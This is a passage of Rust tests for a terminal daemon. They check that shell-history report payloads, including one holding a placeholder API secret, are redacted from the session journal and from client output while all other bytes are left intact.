        let mut out = stream.to_vec();
        let mut from = 0;
        for &c in cuts.iter().chain(std::iter::once(&stream.len())) {
            r.redact(&mut out[from..c]);
            from = c;
        }
        out
    }

    /// The redaction: every `hist` payload is gone; NOTHING else changed —
    /// same length, every other hook parsed at the same offset — and the
    /// original still parses to the reports (the redaction runs after the
    /// scan). Whole, and cut at every byte position, and byte by byte.
    #[test]
    fn the_hist_payload_is_redacted_and_nothing_else() {
        let (s, hexes) = sample_stream();
        let whole = redacted(&s, &[]);
        assert_eq!(whole.len(), s.len());
        let text = String::from_utf8_lossy(&whole).into_owned();
        for h in &hexes {
            assert!(String::from_utf8_lossy(&s).contains(h.as_str()), "premise: the payload is in the stream");
            assert!(!text.contains(h.as_str()), "a hist payload survived the redaction");
        }
        // Only hist payload bytes differ, and only to `0`.
        let changed: Vec<usize> = (0..s.len()).filter(|&i| s[i] != whole[i]).collect();
        assert!(!changed.is_empty());
        assert!(changed.iter().all(|&i| whole[i] == b'0' && s[i].is_ascii_hexdigit()));
        // The plain text that merely LOOKS like a hist body is untouched.
        assert!(text.contains(" text 7717;tok;hist;abcdef\r\n"));
        // The original parses to both reports; the redacted to none, and
        // every other event is the same, at the same offset.
        let before = scan(&s, &[]);
        let after = scan(&whole, &[]);
        let is_hist = |e: &BlockEventAt| matches!(e.2, blocks::HookVerb::Hist { .. });
        assert_eq!(before.iter().filter(|e| is_hist(e)).count(), 3, "premise: three reports in the stream");
        assert!(after.iter().all(|e| !is_hist(e)), "a replay of the redacted stream must yield no hist");
        let others: Vec<&BlockEventAt> = before.iter().filter(|e| !is_hist(e)).collect();
        assert_eq!(others.len(), 5, "premise: 133;A, pre, comp, 133;B, exec");
        assert_eq!(after.iter().collect::<Vec<_>>(), others);
        // Cut anywhere — a payload split across reads and batches — the
        // result is the same.
        for c in 1..s.len() {
            assert_eq!(redacted(&s, &[c]), whole, "cut at {c}");
        }
        let every: Vec<usize> = (1..s.len()).collect();
        assert_eq!(redacted(&s, &every), whole, "byte by byte");
    }

    /// The production ingest: a hooked shell's `hist` report printed
    /// through a REAL session reaches neither the journal on disk nor the
    /// Output an attached client is sent — and the bytes around it do.
    #[test]
    fn a_real_session_journals_and_sends_the_report_redacted() {
        let core = test_core();
        let id = Uuid::new_v4();
        add_ssh_terminal(&core, id);
        let json = r#"{"s":"bash","u":"root","h":"prod","l":"    1  export BINANCE_SECRET=Xy7pQ2mN9vR4tK8w\n"}"#;
        let hex: String = json.bytes().map(|b| format!("{b:02x}")).collect();
        let mut body = b"R301BEGIN".to_vec();
        body.extend_from_slice(&hist_osc("0123456789abcdef", json, false));
        body.extend_from_slice(b"R301END\r\n");
        let file = crate::state::journals_dir().join(format!("{id}.r301.txt"));
        let _ = std::fs::create_dir_all(crate::state::journals_dir());
        std::fs::write(&file, &body).unwrap();
        if let Some(t) = core.state.lock().terminal_mut(id) {
            t.kind = crate::state::TermKind::Custom;
            t.program = "cmd.exe".into();
            t.args = vec!["/d".into(), "/k".into(), format!("type {}", file.display())];
            t.cwd = std::env::temp_dir();
        }
        let gui = attached_client(&core, id, PROTO_MIN);
        let meta = core.state.lock().terminal(id).cloned().expect("meta");
        let mut s = crate::daemon::session::spawn(core.clone(), &meta, 200, 24, crate::daemon::serialize::Preface::default(), None, None)
            .expect("spawn");
        let journal = || {
            let j = core.journal(id).expect("journal");
            let j = j.lock();
            String::from_utf8_lossy(&j.read_range(0, j.absolute_len(), 1 << 20).0).into_owned()
        };
        let deadline = Instant::now() + Duration::from_secs(60);
        let mut sent = Vec::new();
        while !journal().contains("R301END") {
            assert!(Instant::now() < deadline, "the output never reached the journal: {:?}", journal());
            let batch = crate::daemon::testpoint::arm_for("ingest-batch-done", id);
            let _ = batch.recv_timeout(Duration::from_millis(250));
        }
        let _ = s.killer.kill();
        drop(s);
        let _ = std::fs::remove_file(&file);
        sent.extend(
            std::iter::from_fn(|| gui.try_recv().ok())
                .filter_map(|f| crate::protocol::read_frame::<_, D2C>(&mut std::io::Cursor::new(&f[..])).ok())
                .filter_map(|m| match m {
                    D2C::Output { id: x, bytes } if x == id => Some(bytes),
                    _ => None,
                })
                .flatten(),
        );
        let j = journal();
        assert!(j.contains("R301BEGIN"), "premise: the text around the report is journaled");
        assert!(
            j.contains("7717;0123456789abcdef;hist;"),
            "premise: ConPTY passed the report through (else this test proves nothing): {j:?}"
        );
        assert!(!j.contains(&hex), "the journal holds the hist payload");
        assert!(!j.contains("Xy7pQ2mN9vR4tK8w"));
        let sent = String::from_utf8_lossy(&sent).into_owned();
        assert!(sent.contains("R301END"), "premise: the client was sent the output");
        assert!(!sent.contains(&hex), "a client was sent the hist payload");
    }
}
